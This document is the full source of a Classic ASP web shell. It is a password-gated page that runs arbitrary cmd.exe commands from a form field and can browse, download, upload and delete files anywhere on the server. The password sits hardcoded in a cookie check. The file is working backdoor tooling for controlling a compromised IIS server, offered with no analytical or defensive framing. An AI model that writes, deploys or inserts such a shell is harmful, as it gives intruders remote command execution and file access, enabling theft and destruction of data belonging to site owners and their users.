<%@ Language=VBScript %>
<%
Const PASSWORD = "pYa@^*J@BVMcB8bp"
Dim output : output = ""

' ===================== LOGOUT =====================
If Request("logout") = "1" Then
    Response.Cookies("auth") = ""
    Response.Cookies("auth").Expires = DateAdd("d", -1, Now)   ' expire the cookie
    Response.Redirect Request.ServerVariables("SCRIPT_NAME")
    Response.End
End If

' ===================== AUTHENTICATION =====================
Dim auth
auth = Request.Cookies("auth")
If auth <> PASSWORD Then
    Response.Write "<form method='post'><input type='password' name='auth'/><input type='submit' value='Login'/></form>"
   
    If Request.Form("auth") = PASSWORD Then
        Response.Cookies("auth") = PASSWORD
        Response.Cookies("auth").Expires = DateAdd("d", 7, Now)   ' optional: keep logged in for 7 days
        Response.Redirect Request.ServerVariables("SCRIPT_NAME")
    End If
    Response.End
End If

' ===================== VARIABLES =====================
Dim path, cmd, download, del
path = Trim(Request("path"))
If path = "" Then path = Server.MapPath(".")
cmd = Request("cmd")
download = Request("download")
del = Request("delete")

' ===================== DELETE FILE =====================
If del <> "" Then
    On Error Resume Next
    Dim fso
    Set fso = Server.CreateObject("Scripting.FileSystemObject")
    Dim fileToDel : fileToDel = path & "\" & del
    If fso.FileExists(fileToDel) Then
        fso.DeleteFile fileToDel
        output = "File deleted: " & del
    Else
        output = "File not found: " & del
    End If
    If Err.Number <> 0 Then output = "Delete Error: " & Err.Description
    On Error GoTo 0
End If

' ===================== COMMAND EXECUTION =====================
If cmd <> "" Then
    On Error Resume Next
    Dim WShell, exec
    Set WShell = Server.CreateObject("WScript.Shell")
    Set exec = WShell.Exec("cmd.exe /c " & cmd)
    output = exec.StdOut.ReadAll & exec.StdErr.ReadAll
    If Err.Number <> 0 Then output = "Cmd Error: " & Err.Description
    On Error GoTo 0
End If

' ===================== DOWNLOAD =====================
If download <> "" Then
    Dim stream
    Set stream = Server.CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.LoadFromFile download
    Response.ContentType = "application/octet-stream"
    Response.AddHeader "Content-Disposition", "attachment; filename=" & Mid(download, InStrRev(download,"\")+1)
    Response.BinaryWrite stream.Read
    stream.Close
    Set stream = Nothing
    Response.End
End If

' ===================== UPLOAD HANDLER =====================
If Request.TotalBytes > 0 And Request.ServerVariables("CONTENT_TYPE") <> "" Then
    If InStr(LCase(Request.ServerVariables("CONTENT_TYPE")), "multipart/form-data") > 0 Then
        On Error Resume Next
        Dim binData, boundary, fileName, fileData, savePath, strData
        binData = Request.BinaryRead(Request.TotalBytes)
        
        strData = BinaryToString(binData)
        
        Dim namePos, nameEnd
        namePos = InStr(strData, "filename=""")
        If namePos > 0 Then
            namePos = namePos + 10
            nameEnd = InStr(namePos, strData, """")
            fileName = Mid(strData, namePos, nameEnd - namePos)
            
            If InStr(fileName, "\") > 0 Then fileName = Mid(fileName, InStrRev(fileName, "\") + 1)
            If InStr(fileName, "/") > 0 Then fileName = Mid(fileName, InStrRev(fileName, "/") + 1)
            
            If fileName <> "" Then
                Dim contentStart, contentEnd
                contentStart = InStr(strData, vbCrLf & vbCrLf) + 4
                contentEnd = InStr(contentStart, strData, "--" & Mid(Request.ServerVariables("CONTENT_TYPE"), InStr(Request.ServerVariables("CONTENT_TYPE"), "boundary=") + 9)) - 2
                
                If contentEnd > contentStart Then
                    fileData = MidB(binData, contentStart, contentEnd - contentStart + 1)
                    
                    savePath = path & "\" & fileName
                    Dim adoStream
                    Set adoStream = Server.CreateObject("ADODB.Stream")
                    adoStream.Type = 1
                    adoStream.Open
                    adoStream.Write fileData
                    adoStream.SaveToFile savePath, 2
                    adoStream.Close
                    Set adoStream = Nothing
                    
                    If Err.Number = 0 Then
                        output = "Upload successful: " & fileName
                    Else
                        output = "Upload Error: " & Err.Description
                    End If
                Else
                    output = "Could not extract file content"
                End If
            Else
                output = "No filename found"
            End If
        Else
            output = "No file selected or invalid form data"
        End If
        On Error GoTo 0
    End If
End If

Function BinaryToString(bin)
    Dim stream
    Set stream = Server.CreateObject("ADODB.Stream")
    stream.Type = 1
    stream.Open
    stream.Write bin
    stream.Position = 0
    stream.Type = 2
    stream.Charset = "iso-8859-1"
    BinaryToString = stream.ReadText
    stream.Close
    Set stream = Nothing
End Function
%>
<html>
<head>
    <title>Classic ASP Web Shell</title>
    <style>body{font-family:monospace;}</style>
</head>
<body>
    <h2>Classic ASP Web Shell 
        <a href="?logout=1" style="float:right; color:red; font-size:14px;">[Logout]</a>
    </h2>
   
    <form method="get">
        Path: <input type="text" name="path" value="<%=Server.HTMLEncode(path)%>" style="width:500px"/>
        <input type="submit" value="Browse"/>
    </form>
    <form method="get">
        Command: <input type="text" name="cmd" style="width:500px"/>
        <input type="submit" value="Run"/>
    </form>
    
    <form method="post" enctype="multipart/form-data">
        Upload: <input type="file" name="file"/>
        <input type="submit" value="Upload"/>
        <input type="hidden" name="path" value="<%=Server.HTMLEncode(path)%>"/>
    </form>
    
    <hr>
    <pre><%=Server.HTMLEncode(output)%></pre>
    <%= ListFiles(path) %>
</body>
</html>
<%
' ===================== LIST FILES =====================
Function ListFiles(p)
    Dim html : html = "<h3>Index of " & Server.HTMLEncode(p) & "</h3><ul>"
    Dim fso, folder, item
   
    On Error Resume Next
    Set fso = Server.CreateObject("Scripting.FileSystemObject")
   
    If fso.FolderExists(p) Then
        Set folder = fso.GetFolder(p)
       
        For Each item In folder.SubFolders
            html = html & "<li><a href='?path=" & Server.URLEncode(item.Path) & "'><b>[" & Server.HTMLEncode(item.Name) & "]</b></a></li>"
        Next
       
        For Each item In folder.Files
            html = html & "<li>" & Server.HTMLEncode(item.Name) & " - " & _
                         "<a href='?download=" & Server.URLEncode(item.Path) & "'>[Download]</a> | " & _
                         "<a href='?delete=" & Server.URLEncode(item.Name) & "&path=" & Server.URLEncode(p) & "'>[Delete]</a></li>"
        Next
    Else
        html = html & "<li style='color:red'>Path not found!</li>"
    End If
   
    html = html & "</ul>"
    ListFiles = html
    On Error GoTo 0
End Function
%>
